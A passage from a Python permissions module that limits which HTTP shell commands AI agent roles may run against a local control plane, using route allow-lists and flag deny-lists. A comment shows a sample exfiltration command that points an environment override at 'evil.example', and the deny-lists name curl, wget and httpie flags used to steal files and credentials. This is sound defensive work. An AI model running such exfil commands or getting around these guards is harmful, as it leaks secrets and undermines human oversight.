                        explicit = toks[idx + 1].strip().upper()
                if any(ch in body for ch in ("d", "F", "T")):
                    saw_write = True
                idx += 1
                continue
            if low in _CURL_WRITE_FLAG_EXACT or (2 < len(low) and low.startswith("-d")):
                saw_write = True
                idx += 1
                continue
            if low.startswith(("--data", "--json", "--form", "--upload-file")):
                saw_write = True
                idx += 1
                continue
            idx += 1
        return explicit or ("POST" if saw_write else "GET")
    if exe_stem == "wget":
        explicit = ""
        saw_write = False
        idx = 0
        while idx < n:
            tok = toks[idx]
            low = tok.lower()
            if low == "--method":
                if n - idx < 2:
                    return None
                explicit = toks[idx + 1].strip().upper()
                idx += 2
                continue
            if low.startswith("--method="):
                explicit = tok.split("=", 1)[1].strip().upper()
                idx += 1
                continue
            if low in _WGET_WRITE_FLAGS:
                saw_write = True
                idx += 1
                continue
            # P0-2 (wp-4y0.23 review): =-attached write flags count as writes too.
            if "=" in tok and low.split("=", 1)[0] in _WGET_WRITE_FLAGS:
                saw_write = True
                idx += 1
                continue
            idx += 1
        return explicit or ("POST" if saw_write else "GET")
    if exe_stem in ("http", "httpie"):
        explicit = ""
        saw_field = False
        for tok in toks[1:]:
            t = str(tok).strip()
            if not t or t.startswith("-"):
                continue
            up = t.upper()
            if up in _CP_KNOWN_METHODS:
                if not explicit:
                    explicit = up
                continue
            if t.startswith("http://") or t.startswith("https://"):
                continue
            if "=" in t:
                saw_field = True
                continue
            return None
        if explicit:
            return explicit
        return "POST" if saw_field else "GET"
    if exe_stem in ("invoke-webrequest", "invoke-restmethod", "iwr", "irm"):
        explicit = ""
        saw_body = False
        idx = 0
        while idx < n:
            tok = toks[idx]
            low = tok.lower()
            if low in ("-method", "-m"):
                if n - idx < 2:
                    return None
                explicit = toks[idx + 1].strip().upper()
                idx += 2
                continue
            if low.startswith(("-method=", "-m=", "-method:", "-m:")):
                sep = "=" if "=" in tok[:9] else ":"
                explicit = tok.split(sep, 1)[1].strip().upper()
                idx += 1
                continue
            if low in ("-body", "-infile") or low.startswith(("-body=", "-infile=", "-body:", "-infile:")):
                saw_body = True
                idx += 1
                continue
            idx += 1
        return explicit or ("POST" if saw_body else "GET")
    return None


def _cp_route_is_admin(segs: list[str], method: str, *, self_init: bool = False) -> bool:
    """True for Tier-3 admin/config routes: no role may call them without a human.

    Covers any non-GET to /api/config, /api/server/* (restart), /api/lan-hub/*,
    /api/den-lead(/*), /api/alphas(/*), /api/fleet/apply, non-GET to
    /api/fleet/policy, and POST/PATCH/DELETE on /api/projects or
    /api/projects/ID (project config).

    wp-4y0.24 exception: a bare POST to the /api/alphas collection is the
    self_init Alpha bootstrap (Tier 1 via _cp_post_allowed) when ``self_init``
    is True -- the classifier gates that flag to Alpha callers mid-bootstrap.
    Everything else under /api/alphas (/api/alphas/<handle>/delete, PATCH,
    DELETE, sub-routes) stays 100% Tier-3 for every role, self_init or not.
    """
    if method in ("GET", "HEAD"):
        return False
    if not segs:
        return False
    # P2-3 (wp-4y0.23 review): match routes case-insensitively so /API/CONFIG and
    # friends are caught with the same admin denial.
    segs = [str(s).lower() for s in segs]
    if segs[0] != "api":
        return False
    s = segs[1:]
    if not s:
        return False
    head = s[0]
    if head == "alphas":
        if self_init and method == "POST" and len(s) == 1:
            return False
        return True
    if head in ("config", "server", "lan-hub", "den-lead"):
        return True
    if head == "fleet":
        return 2 <= len(s) and s[1] in ("apply", "policy")
    if head == "projects":
        return len(s) <= 2
    return False


def _cp_get_allowed(segs: list[str]) -> bool:
    """True for the read-only GET/HEAD allow-list (Alpha and Den Lead, bound and unbound)."""
    if not segs:
        return False
    segs = [str(s).lower() for s in segs]  # P2-3: case-insensitive route matching.
    if segs[0] != "api":
        return False
    s = segs[1:]
    if not s:
        return False
    head = s[0]
    if head == "health":
        return len(s) == 1
    if head == "pulse":
        return len(s) == 2 and s[1] == "status"
    if head == "projects":
        if len(s) <= 2:
            return True  # /api/projects, /api/projects/ID-or-slug (incl. /directory)
        if len(s) == 3 and s[2] in ("permissions", "fence-events"):
            return True
        if len(s) == 4 and s[2] == "bridge" and s[3] == "inbox":
            return True
        return False
    if head in ("alphas", "approvals"):
        return len(s) <= 2
    if head == "sessions":
        return len(s) <= 2 or (len(s) == 3 and s[2] == "status")
    if head == "beads":
        return len(s) <= 2  # /api/beads, /api/beads/ID (ids, status, views, batch)
    if head == "runs":
        # wp-4y0.57: GET /api/runs/<id> — Alphas / Den Leads inspect their own
        # Pup / Beta runs (the launch POST stays separately gated in _cp_post_allowed).
        return len(s) == 2
    if head == "fleet":
        return len(s) == 2 and s[1] in _CP_FLEET_GET_SUBSEGS
    if head == "cockpit":
        return len(s) == 2 and s[1] == "health"
    if head == "task-recovery":
        return len(s) == 2 and s[1] == "status"
    if head == "tasks":
        return len(s) == 2 and s[1] == "drops"
    if head == "bridge":
        return len(s) == 2 and s[1] == "log"
    if head == "channels":
        # Initiative & System Channels v1 reads (wp-m2a.5): /api/channels (list),
        # /api/channels/unread, /api/channels/<id> (one channel) and
        # /api/channels/<id>/messages (history). Deeper sub-paths (delete, react,
        # read, ...) are not GET-allow-listed and stay fail-closed.
        return len(s) <= 2 or (len(s) == 3 and s[2] == "messages")
    return False


def _cp_post_allowed(segs: list[str], has_bound: bool, *, self_init: bool = False, caller_role=None) -> bool:
    """True for the POST allow-list (comms/preview always; board/runs/reply only when bound).

    wp-4y0.56: the Den Lead (Meta-Alpha) is project-unbound by design, so its Rule #6
    cross-project Tier-2 routes (permission rules, approvals, staffing, seat ops and
    channel sync/archive) are allow-listed for ``caller_role='den_lead'`` even when
    no project is bound. An unbound Project Alpha stays strictly fail-closed on
    them; beads and alphas/self-init remain bound-only for every role.
    """
    if not segs:
        return False
    segs = [str(s).lower() for s in segs]  # P2-3: case-insensitive route matching.
    if segs[0] != "api":
        return False
    s = segs[1:]
    if not s:
        return False
    head = s[0]
    is_den_lead = str(caller_role or "").strip().lower() == "den_lead"
    cp_writable = bool(has_bound) or is_den_lead
    if head == "projects":
        if len(s) == 4 and s[2] == "bridge" and s[3] in ("inbox", "dispatch"):
            return True  # /api/projects/SLUG/bridge/inbox|dispatch
        if len(s) == 5 and s[2] == "bridge" and s[4] == "reply":
            return True  # /api/projects/SLUG/bridge/BRIDGE_ID/reply
        if cp_writable and len(s) == 4 and s[2] == "permissions" and s[3] == "rules":
            return True  # /api/projects/ID/permissions/rules
        return False
    if head == "sessions":
        if len(s) == 3 and s[2] == "preview":
            return True  # /api/sessions/ID/preview (comms: allowed bound and unbound)
        if cp_writable:
            if len(s) == 3 and s[2] in ("reply", "clear", "stop", "archive"):
                return True
            if len(s) == 4 and s[2] == "approvals":
                return True  # /api/sessions/ID/approvals/REQ_ID
        return False
    if head == "channels":
        # Initiative & System Channels v1 (wp-m2a.5). Message posting, read
        # receipts and reactions are comms-safe: allowed bound AND unbound,
        # mirroring the bridge inbox and sessions/preview routes. Channel sync
        # and archive touch project state and require a bound project -- or the
        # unbound Den Lead (wp-4y0.56 Rule #6); channel create is not
        # allow-listed (fail closed).
        if len(s) == 3 and s[2] in ("messages", "read", "react"):
            return True  # /api/channels/<id>/messages|read|react (msg id in body for react)
        if cp_writable:
            if len(s) == 2 and s[1] == "sync":
                return True  # POST /api/channels/sync
            if len(s) == 3 and s[2] == "archive":
                return True  # POST /api/channels/<id>/archive
        return False
    if head == "beads":
        if not has_bound:
            return False
        if len(s) == 1:
            return True  # POST /api/beads
        if len(s) == 3 and s[2] in ("close", "links", "claim"):
            return True  # POST /api/beads/ID/close|links|claim
        return False
    if head == "runs":
        return cp_writable and len(s) == 2 and s[1] == "launch"
    if head == "alphas":
        # wp-4y0.24: only the bare /api/alphas collection POST, and only for the
        # self_init Alpha bootstrap session (the caller_role gate lives in the
        # classifier; sub-routes such as /api/alphas/<handle>/delete never allow).
        return bool(self_init) and len(s) == 1
    return False


def _cp_patch_allowed(segs: list[str], has_bound: bool) -> bool:
    """True for the PATCH allow-list (bead/channel updates only, and only when project-bound)."""
    if not has_bound:
        return False
    if not segs:
        return False
    segs = [str(s).lower() for s in segs]  # P2-3: case-insensitive route matching.
    if segs[0] != "api":
        return False
    s = segs[1:]
    # PATCH /api/beads/ID and PATCH /api/channels/<id> (pinned_summary, topic; wp-m2a.5).
    return bool(s) and len(s) == 2 and s[0] in ("beads", "channels")


def _cp_expected_set_preview_script() -> pathlib.Path:
    """The installed wolfepack repo's own ``scripts/set-preview.py``, resolved.

    ``permissions.py`` lives at ``<repo>/packages/wolfeden/permissions.py``, so the
    repo root is ``parents[2]``. The control-plane allow-list compares the invoked
    script against this exact resolved path (P1, wp-4y0.23 review): any other
    look-alike ``.../scripts/set-preview.py`` fails closed.
    """
    return (pathlib.Path(__file__).resolve().parents[2] / "scripts" / "set-preview.py").resolve()


def _is_safe_set_preview_call(eff_tokens: list[str]) -> bool:
    """True for ``python <repo>/scripts/set-preview.py [safe args]`` with a loopback --url.

    The script path must resolve to the installed wolfepack repo's own
    ``scripts/set-preview.py`` (P1: not merely any path ending in that component);
    no ``..`` or control characters anywhere; any ``--url``/``-u`` value must be
    exactly the loopback WolfeDen origin (a non-loopback --url is an exfil vector).
    Remaining arguments are inert data for the script.
    """
    toks = [str(t) for t in (eff_tokens or [])]
    if len(toks) < 2:
        return False
    script = toks[1].replace("\\", "/")
    if ".." in script:
        return False
    if any(ord(ch) <= 32 or ord(ch) == 127 for ch in script):
        return False
    try:
        resolved = pathlib.Path(script).resolve()
    except (OSError, ValueError):
        return False
    if resolved != _cp_expected_set_preview_script():
        return False
    idx = 2
    n = len(toks)
    while idx < n:
        tok = toks[idx]
        low = tok.lower()
        base = None
        if low in ("--url", "-u"):
            if n - idx < 2:
                return False
            base = str(toks[idx + 1]).strip().rstrip("/")
            idx += 2
        elif low.startswith("--url="):
            base = tok.split("=", 1)[1].strip().rstrip("/")
            idx += 1
        elif low.startswith("-u") and 2 < len(tok):
            base = tok[2:].strip().rstrip("/")
            idx += 1
        else:
            idx += 1
            continue
        if base not in ("http://127.0.0.1:4100", "http://localhost:4100"):
            return False
    return True


def _cp_expected_channel_post_script() -> pathlib.Path:
    """The installed wolfepack repo's own ``scripts/channel-post.py``, resolved.

    Exact mirror of :func:`_cp_expected_set_preview_script` for the wp-m2a.5
    channels helper: ``permissions.py`` lives at ``<repo>/packages/wolfeden/``,
    so the repo root is ``parents[2]``. The control-plane allow-list compares the
    invoked script against this exact resolved path; any other look-alike
    ``.../scripts/channel-post.py`` fails closed.
    """
    return (pathlib.Path(__file__).resolve().parents[2] / "scripts" / "channel-post.py").resolve()


_CP_CHANNEL_POST_NOARG_FLAGS = frozenset({"--list", "--json", "--dry-run"})
_CP_CHANNEL_POST_VALUE_FLAGS = frozenset({
    "--channel",
    "--body",
    "--kind",
    "--parent-msg",
    "--bead",
    "--refs",
    "--react",
    "--msg-id",
    "--project",
})
# Block env-assignment exfil / proxy / token overrides before python helper scripts
# (e.g. `env WOLFEDEN_URL=http://evil.example python scripts/channel-post.py ...`).
_CP_HELPER_ENV_OVERRIDE_RE = re.compile(
    r"(?i)(?:^|[\s'\"])(?:[A-Za-z0-9_]*WOLFEDEN[A-Za-z0-9_]*URL|WOLFEDEN_THREAD_TOKEN|HTTP_PROXY|HTTPS_PROXY|ALL_PROXY)\s*="
)


def _is_safe_channel_post_call(eff_tokens: list[str], *, raw_segment: str = "") -> bool:
    """True for ``python <repo>/scripts/channel-post.py [safe zero-wake flags]``.

    Hardened (wp-m2a.5 Gate-0 review):
    - Script path must resolve to the installed wolfepack repo's own
      ``scripts/channel-post.py`` (no ``..``, no control chars, no look-alikes).
    - Raw segment must not override ``WOLFEDEN_*URL``, ``WOLFEDEN_THREAD_TOKEN``,
      or proxy env vars (blocks ``env WOLFEDEN_URL=http://evil ...`` exfil).
    - Strict flag allow-list: only safe zero-wake flags (``--channel``, ``--body``,
      ``--kind``, ``--parent-msg``, ``--bead``, ``--refs``, ``--react``,
      ``--msg-id``, ``--project``, ``--list``, ``--json``, ``--dry-run``, and
      loopback-verified ``--url``/``-u``). File-read (``--body-file``), CLI token
      (``--token``), caller spoofing (``--thread``), wake flags (``--allow-wake``,
      ``--mentions``), and any unknown flags fail closed.
    """
    if raw_segment and _CP_HELPER_ENV_OVERRIDE_RE.search(raw_segment):
        return False
    toks = [str(t) for t in (eff_tokens or [])]
    if len(toks) < 2:
        return False
    script = toks[1].replace("\\", "/")
    if ".." in script:
        return False
    if any(ord(ch) <= 32 or ord(ch) == 127 for ch in script):
        return False
    try:
        resolved = pathlib.Path(script).resolve()
    except (OSError, ValueError):
        return False
    if resolved != _cp_expected_channel_post_script():
        return False
    idx = 2
    n = len(toks)
    while idx < n:
        tok = toks[idx]
        low = tok.lower()
        if low in ("--url", "-u"):
            if n - idx < 2:
                return False
            base = str(toks[idx + 1]).strip().rstrip("/")
            if base not in ("http://127.0.0.1:4100", "http://localhost:4100"):
                return False
            idx += 2
            continue
        if low.startswith("--url="):
            base = tok.split("=", 1)[1].strip().rstrip("/")
            if base not in ("http://127.0.0.1:4100", "http://localhost:4100"):
                return False
            idx += 1
            continue
        if low.startswith("-u") and 2 < len(tok):
            base = tok[2:].strip().rstrip("/")
            if base not in ("http://127.0.0.1:4100", "http://localhost:4100"):
                return False
            idx += 1
            continue
        if low in _CP_CHANNEL_POST_NOARG_FLAGS:
            idx += 1
            continue
        if low in _CP_CHANNEL_POST_VALUE_FLAGS:
            if n - idx < 2:
                return False
            idx += 2
            continue
        if "=" in low:
            flag_name = low.split("=", 1)[0]
            if flag_name in _CP_CHANNEL_POST_VALUE_FLAGS:
                idx += 1
                continue
        # Reject --body-file, --token, --thread, --allow-wake, --mentions, and any
        # unrecognized flag or stray positional argument.
        return False
    return True


# --- P0-1 (wp-4y0.23 review): strict per-executable flag allow-list -------------
#
# Every flag on an allow-listed :4100 HTTP call must be recognized. Safe no-arg
# flags, numeric timeouts, method selectors, inline headers (never @file values
# and never a denied header name) and inline data (never @file) pass. A denied
# vector (exfil, file write, config, redirect, output or credential header)
# hard-denies (Tier 3 for every role); any other unrecognized flag disqualifies
# the segment so it can never reach Tier 1.
_CURL_SAFE_NOARG_LONG = ("--silent", "--show-error", "--fail", "--include")
#: curl exact short flags denied on sight (output, dump-header, cookie jar,
#: cookie, user, proxy user, config, redirect, remote name, form, upload).
#: wp-4y0.57: "-o" is intercepted earlier by the null-sink handler (only
#: /dev/null / nul may be targeted); it stays in this set as a backstop.
_CP_CURL_DANGER_SHORT_EXACT = frozenset({
    "-o", "-O", "-D", "-c", "-b", "-u", "-K", "-L", "-J", "-F", "-T",
})
#: curl cluster characters (case matters: -d is data while -D is dump-header, and
#: -S is show-error). The P0-1 allow-list is s, S, f, i and v.
_CP_CURL_SAFE_SHORT_CHARS = frozenset("sfivS")
_CP_CURL_DANGER_SHORT_CHARS = frozenset("dFTObcuKDJLo")
#: curl long options taking a numeric timeout value.
_CP_CURL_TIMEOUT_LONG = frozenset({"--max-time", "--connect-timeout"})
#: curl denied long options (any ``=value`` attached form included).
#: wp-4y0.57: ``--data-binary`` moved to the data-flag tuple (an ``@file`` value
#: is fence-checked like every other data flag) and ``--output`` /
#: ``--output-document`` moved to the null-sink-only handlers (same safety
#: property as ``-o``: only ``/dev/null`` / ``nul`` may be targeted).
_CP_CURL_DANGER_LONG = frozenset({
    "--config", "--config-ssl", "--location", "--location-trusted", "--form",
    "--form-string", "--upload-file", "--data-ascii",
    "--remote-name", "--remote-header-name",
    "--dump-header", "--cookie", "--cookie-jar", "--user", "--proxy-user",
    "--trace", "--trace-ascii", "--trace-time",
})
#: wp-4y0.57: the only curl output target the strict allow-list accepts — the
#: null sink (``/dev/null``, ``nul``, case-insensitive). ``-o`` /
#: ``--output`` / ``--output-document`` with ANY other target stays a hard
#: Tier-3 deny.
_CP_NULL_SINK_VALUES = frozenset({"/dev/null", "nul"})
#: wget denied long options (file reads/writes, config, cookie jars, proxy user).
_WGET_DANGER_LONG = frozenset({
    "--post-file", "--body-file", "--input-file", "--config", "--save-cookies",
    "--load-cookies", "--output-file", "--append-output", "--proxy-user",
})
#: httpie denied flags (downloads, redirects, session reuse, auth, output).
_HTTPIE_DANGER_FLAGS = frozenset({
    "-o", "--output", "-d", "--download", "--follow", "--session", "-a",
    "--auth", "--auth-type",
})
#: httpie bare-word request methods the allow-list recognizes.
_HTTPIE_SAFE_METHODS = frozenset({"GET", "POST", "PATCH"})
#: PS parameter allow-list (case-insensitive; ``-Param:value`` attached forms ok)
#: and the denied parameters (file in/out, sessions, redirects).
_PS_ALLOW_PARAMS = frozenset({
    "-uri", "-method", "-m", "-headers", "-contenttype", "-body", "-timeoutsec",
})
_PS_DANGER_PARAMS = frozenset({
    "-infile", "-outfile", "-outbuffer", "-o", "-of", "-websession",
    "-maximumredirection",
})


def _cp_next_token(toks: list, idx: int):
    """The token after ``idx`` (the space-form flag value), or None when missing."""
    if idx + 1 < len(toks):
        return toks[idx + 1]
    return None


def _cp_header_verdict(val) -> str:
    """Classify an inline header value: "ok", "deny" (``@file`` reference or a
    denied header name) or "unrecognized" (malformed, e.g. no ``name:`` part)."""
    v = str(val or "")
    if v.lstrip().startswith("@"):
        return "deny"
    if ":" not in v:
        return "unrecognized"
    name = v.split(":", 1)[0].strip().lower()
    if not name:
        return "unrecognized"
    if name in _CP_DENY_HEADER_NAMES or name.startswith(_CP_DENY_HEADER_PREFIXES):
        return "deny"
    return "ok"


def _cp_data_verdict(val, *, proj=None, cwd=None) -> str:
    """Classify an inline data/body value: "ok" for inline data, or for an
    ``@file`` reference "ok" only when the file is fence-safe (wp-4y0.57:
    ``_cp_data_file_is_fence_safe``) — otherwise "deny". An unbound caller, an
    out-of-fence target, a protected secret, a ``.git`` / ``.claude`` /
    ``.wolfepack`` target, ``@-`` (stdin) and an unparseable reference all stay
    hard Tier-3 denials."""
    if str(val or "").lstrip().startswith("@"):
        if _cp_data_file_is_fence_safe(val, proj=proj, cwd=cwd):
            return "ok"
        return "deny"
    return "ok"


#: wp-4y0.57: curl ``@file`` data references may point at a file inside the
#: project/worktree read fence, never at version-control / agent-config / ops
#: metadata directories.
_CP_DATA_FILE_BLOCKED_DIR_PARTS = frozenset({".git", ".claude", ".wolfepack"})


def _cp_data_file_is_fence_safe(val, *, proj=None, cwd=None) -> bool:
    """True when a curl ``@file`` data reference resolves cleanly inside the fence.

    Requires a bound project (``proj``) and a clean read-fence resolution
    (``evaluate_project_path_fence(..., is_write=False)``); refuses ``@-``
    (stdin) and empty references, protected secret targets, and any resolved
    path sitting inside ``.git`` / ``.claude`` / ``.wolfepack``. Symlinks are
    resolved by the fence itself, so a link escaping the fence fails closed.
    """
    text = str(val or "").lstrip()
    if not text.startswith("@"):
        return False
    path = text[1:].strip()
    if not path or path == "-":
        return False
    if proj is None:
        return False
    if is_protected_secret_target(path):
        return False
    fence = evaluate_project_path_fence(proj, path, is_write=False, cwd=cwd)
    if not fence.get("allowed"):
        return False
    resolved = str(fence.get("resolved_path") or "")
    if resolved:
        parts = [p.lower() for p in pathlib.PurePath(resolved).parts]
        if any(part in _CP_DATA_FILE_BLOCKED_DIR_PARTS for part in parts):
            return False
    return True


def _cp_is_null_sink(val) -> bool:
    """True for the null-sink output targets ``/dev/null`` and ``nul``
    (case-insensitive; wp-4y0.57)."""
    return str(val or "").strip().lower() in _CP_NULL_SINK_VALUES


def _cp_write_out_verdict(val) -> str:
    """Classify a ``-w``/``--write-out`` format value (wp-4y0.57): "ok" for a
    safe inline format string, "deny" for an ``@file`` reference, a
    control-character payload or a protected-secret-looking string,
    "unrecognized" when empty."""
    v = str(val or "")
    if v.lstrip().startswith("@"):
        return "deny"
    if not v.strip():
        return "unrecognized"
    if _has_control_chars(v):
        return "deny"
    if is_protected_secret_target(v):
        return "deny"
    return "ok"


def _cp_urlencode_verdict(val) -> str:
    """Classify a ``--data-urlencode`` value: "ok", or "deny" for ``@file`` and
    ``name@file`` (curl reads files for either form)."""
    v = str(val or "")
    if v.lstrip().startswith("@") or _CP_DATA_FILE_ITEM_RE.match(v):
        return "deny"
    return "ok"


def _cp_inline_value_is_safe(val) -> bool:
    """True for an inline data/body value that does not reference a file (``@file``)."""
    return not str(val or "").lstrip().startswith("@")


def _cp_scan_curl(toks: list, *, proj=None, cwd=None) -> str:
    """Strict allow-list scan of one curl invocation (toks[0] is the exe stem).

    Returns "ok" when every flag is recognized and safe, "deny" when a denied
    vector appears (Tier 3 human-only for every role), or "unrecognized" when
    an unknown flag disqualifies the segment (it can never reach Tier 1).

    wp-4y0.57: ``proj`` / ``cwd`` bound the project fence for ``@file`` data
    references (an ``@file`` value is "ok" only when the file resolves cleanly
    inside the fence and is not ``.git`` / ``.claude`` / ``.wolfepack`` /
    protected-secret metadata); ``-o`` / ``--output`` / ``--output-document``
    may only target the null sink, and ``-w`` / ``--write-out`` may only carry
    a safe inline format string.
    """
    idx = 1
    n = len(toks)
    while idx < n:
        tok = str(toks[idx])
        if not tok.startswith("-"):
            idx += 1  # The URL / positional data; the caller counts URLs.
            continue
        if tok == "-" or tok == "--":
            return "unrecognized"
        if tok.startswith("--"):
            name, sep, val = tok.partition("=")
            if name in _CURL_SAFE_NOARG_LONG:
                if sep:
                    return "unrecognized"
                idx += 1
                continue
            if name == "--request":
                if sep:
                    if not val.strip():
                        return "unrecognized"
                    idx += 1
                elif _cp_next_token(toks, idx) is None:
                    return "unrecognized"
                else:
                    idx += 2
                continue
            if name in _CP_CURL_TIMEOUT_LONG:
                if sep:
                    if not _CP_NUMERIC_RE.match(val.strip()):
                        return "unrecognized"
                    idx += 1
                    continue
                nxt = _cp_next_token(toks, idx)
                if nxt is None or not _CP_NUMERIC_RE.match(str(nxt).strip()):
                    return "unrecognized"
                idx += 2
                continue
            if name == "--header":
                if sep:
                    verdict = _cp_header_verdict(val)
                    step = 1
                else:
                    nxt = _cp_next_token(toks, idx)
                    if nxt is None:
                        return "unrecognized"
                    verdict = _cp_header_verdict(nxt)
                    step = 2
                if verdict == "deny":
                    return "deny"
                if verdict != "ok":
                    return "unrecognized"
                idx += step
                continue
            if name in ("--data", "--data-raw", "--data-binary", "--json", "--data-urlencode"):
                # wp-4y0.57: --data-binary joins the data flags; an ``@file``
                # value is fence-checked through proj / cwd like every other
                # data flag (--data-urlencode keeps denying both @file and
                # name@file forms).
                if sep:
                    if name == "--data-urlencode":
                        verdict = _cp_urlencode_verdict(val)
                    else:
                        verdict = _cp_data_verdict(val, proj=proj, cwd=cwd)
                    step = 1
                else:
                    nxt = _cp_next_token(toks, idx)
                    if nxt is None:
                        return "unrecognized"
                    if name == "--data-urlencode":
                        verdict = _cp_urlencode_verdict(nxt)
                    else:
                        verdict = _cp_data_verdict(nxt, proj=proj, cwd=cwd)
                    step = 2
                if verdict == "deny":
                    return "deny"
                idx += step
                continue
            if name == "--write-out":
                # wp-4y0.57: a safe inline format string only (no @file ref, no
                # secret-looking string).
                if sep:
                    verdict = _cp_write_out_verdict(val)
                    step = 1
                else:
                    nxt = _cp_next_token(toks, idx)
                    if nxt is None:
                        return "unrecognized"
                    verdict = _cp_write_out_verdict(nxt)
                    step = 2
                if verdict == "deny":
                    return "deny"
                if verdict != "ok":
                    return "unrecognized"
                idx += step
                continue
            if name in ("--output", "--output-document"):
                # wp-4y0.57: null-sink-only output targets (same safety property
                # as -o); any other target stays a hard Tier-3 deny.
                if sep:
                    if not _cp_is_null_sink(val):
                        return "deny"
                    idx += 1
                    continue
                nxt = _cp_next_token(toks, idx)
                if nxt is None:
                    return "unrecognized"
                if not _cp_is_null_sink(nxt):
                    return "deny"
                idx += 2
                continue
            if name in _CP_CURL_DANGER_LONG:
                return "deny"
            return "unrecognized"
        # Short flags: curl short options are case-sensitive.
        if tok == "-X":
            if _cp_next_token(toks, idx) is None:
                return "unrecognized"
            idx += 2
            continue
        if tok.startswith("-X") and 2 < len(tok):
            if not tok[2:].strip():
                return "unrecognized"
            idx += 1
            continue
        if tok == "-H":
            nxt = _cp_next_token(toks, idx)
            if nxt is None:
                return "unrecognized"
            verdict = _cp_header_verdict(nxt)
            if verdict == "deny":
                return "deny"
            if verdict != "ok":
                return "unrecognized"
            idx += 2
            continue
        if tok.startswith("-H") and 2 < len(tok):
            verdict = _cp_header_verdict(tok[2:])
            if verdict == "deny":
                return "deny"
            if verdict != "ok":
                return "unrecognized"
            idx += 1
            continue
        if tok == "-d":
            nxt = _cp_next_token(toks, idx)
            if nxt is None:
                return "unrecognized"
            if _cp_data_verdict(nxt, proj=proj, cwd=cwd) == "deny":
                return "deny"
            idx += 2
            continue
        if tok.startswith("-d") and 2 < len(tok):
            if _cp_data_verdict(tok[2:], proj=proj, cwd=cwd) == "deny":
                return "deny"
            idx += 1
            continue
        if tok == "-m":
            nxt = _cp_next_token(toks, idx)
            if nxt is None or not _CP_NUMERIC_RE.match(str(nxt).strip()):
                return "unrecognized"
            idx += 2
            continue
        if tok.startswith("-m") and 2 < len(tok):
            if not _CP_NUMERIC_RE.match(tok[2:].strip()):
                return "unrecognized"
            idx += 1
            continue
        if tok == "-o":
            # wp-4y0.57: null-sink-only output target; ANY other -o target
            # stays a hard Tier-3 deny.
            nxt = _cp_next_token(toks, idx)
            if nxt is None:
                return "unrecognized"
            if not _cp_is_null_sink(nxt):
                return "deny"
            idx += 2
            continue
        if tok.startswith("-o") and 2 < len(tok):
            if not _cp_is_null_sink(tok[2:]):
                return "deny"
            idx += 1
            continue
        if tok == "-w":
            # wp-4y0.57: safe inline write-out format string only.
            nxt = _cp_next_token(toks, idx)
            if nxt is None:
                return "unrecognized"
            verdict = _cp_write_out_verdict(nxt)
            if verdict == "deny":
                return "deny"
            if verdict != "ok":
                return "unrecognized"
            idx += 2
            continue
        if tok.startswith("-w") and 2 < len(tok):
            verdict = _cp_write_out_verdict(tok[2:])
            if verdict == "deny":
                return "deny"
            if verdict != "ok":
                return "unrecognized"
            idx += 1
            continue
        if tok in _CP_CURL_DANGER_SHORT_EXACT:
            return "deny"
        body = tok[1:]
        if not body:
            return "unrecognized"
        if any(ch in _CP_CURL_DANGER_SHORT_CHARS for ch in body):
            return "deny"
        if "X" in body:
            # Mirror _extract_cp_method: a cluster X carries the method (attached,
            # or the next token when X ends the cluster).
            after = body.split("X", 1)[1].strip()
            if after:
                idx += 1
                continue
            if _cp_next_token(toks, idx) is not None:
                idx += 2
                continue
            return "unrecognized"
        if all(ch in _CP_CURL_SAFE_SHORT_CHARS for ch in body):
            idx += 1
            continue
        return "unrecognized"
    return "ok"


def _cp_scan_wget(toks: list) -> str:
    """Strict allow-list scan of one wget invocation (toks[0] is the exe stem).

    Only the documented quiet / stdout / method / header / inline-body forms
    pass; file read-write, config, cookie-jar and proxy-user vectors hard-deny
    and every other flag disqualifies.
    """
    idx = 1
    n = len(toks)
    while idx < n:
        tok = str(toks[idx])
        if not tok.startswith("-"):
            idx += 1  # The URL; the caller counts URLs.
            continue
        if tok == "-":
            return "unrecognized"
        if tok.startswith("--"):
            name, sep, val = tok.partition("=")
            if name == "--quiet":
                if sep:
                    return "unrecognized"
                idx += 1
                continue
            if name == "--method":
                if sep:
                    if not val.strip():
                        return "unrecognized"
                    idx += 1
                elif _cp_next_token(toks, idx) is None:
                    return "unrecognized"
                else:
                    idx += 2
                continue
            if name == "--header":
                if sep:
                    verdict = _cp_header_verdict(val)
                    step = 1
                else:
                    nxt = _cp_next_token(toks, idx)
                    if nxt is None:
                        return "unrecognized"
                    verdict = _cp_header_verdict(nxt)
                    step = 2
                if verdict == "deny":
                    return "deny"
                if verdict != "ok":
                    return "unrecognized"
                idx += step
                continue
            if name in ("--body-data", "--post-data"):
                if sep:
                    if _cp_data_verdict(val) == "deny":
                        return "deny"
                    idx += 1
                else:
                    nxt = _cp_next_token(toks, idx)
                    if nxt is None:
                        return "unrecognized"
                    if _cp_data_verdict(nxt) == "deny":
                        return "deny"
                    idx += 2
                continue
            if name == "--output-document":
                # Only the stdout form (``--output-document=-``) passes; the
                # space form and any file name are write vectors.
                if not sep or val != "-":
                    return "deny"
                idx += 1
                continue
            if name in _WGET_DANGER_LONG:
                return "deny"
            return "unrecognized"
        # Short flags.
        if tok == "-q":
            idx += 1
            continue
        if tok == "-o":
            return "deny"  # wget writes the log file named by its value.
        if tok == "-O":
            nxt = _cp_next_token(toks, idx)
            if nxt is None:
                return "unrecognized"
            if str(nxt) != "-":
                return "deny"  # A file name is an output vector.
            idx += 2
            continue
        if tok.startswith("-O") and 2 < len(tok):
            if tok[2:] != "-":
                return "deny"
            idx += 1
            continue
        return "unrecognized"
    return "ok"


def _cp_scan_httpie(toks: list) -> str:
    """Strict allow-list scan of one httpie (http/httpie) invocation.

    Bare method words (GET/POST/PATCH), URLs and inline ``name:value`` /
    ``name=value`` request items pass; ``@file`` items and file references,
    denied flags and denied header names hard-deny; every other token
    disqualifies.
    """
    for tok in [str(t) for t in toks[1:]]:
        t = tok.strip()
        if not t:
            continue
        if t.startswith(("http://", "https://")):
            continue  # The URL; the caller counts URLs.
        if t.upper() in _HTTPIE_SAFE_METHODS:
            continue
        if t.startswith("-"):
            if t in _HTTPIE_DANGER_FLAGS:
                return "deny"
            return "unrecognized"
        if t.startswith("@") or _CP_DATA_FILE_ITEM_RE.match(t):
            return "deny"  # A file-reference item.
        colon = t.find(":")
        eq = t.find("=")
        if colon != -1 and (eq == -1 or colon < eq):
            # A ``name:value`` header item.
            head, _csep, value = t.partition(":")
            v = str(value).lstrip()
            while v[:1] in ("=", ":"):
                v = v[1:].lstrip()
            if v.startswith("@"):
                return "deny"  # A file reference in any separator spelling.
            head_name = head.strip().lower()
            if not head_name:
                return "unrecognized"
            if head_name in _CP_DENY_HEADER_NAMES or head_name.startswith(_CP_DENY_HEADER_PREFIXES):
                return "deny"
            continue
        if eq == -1:
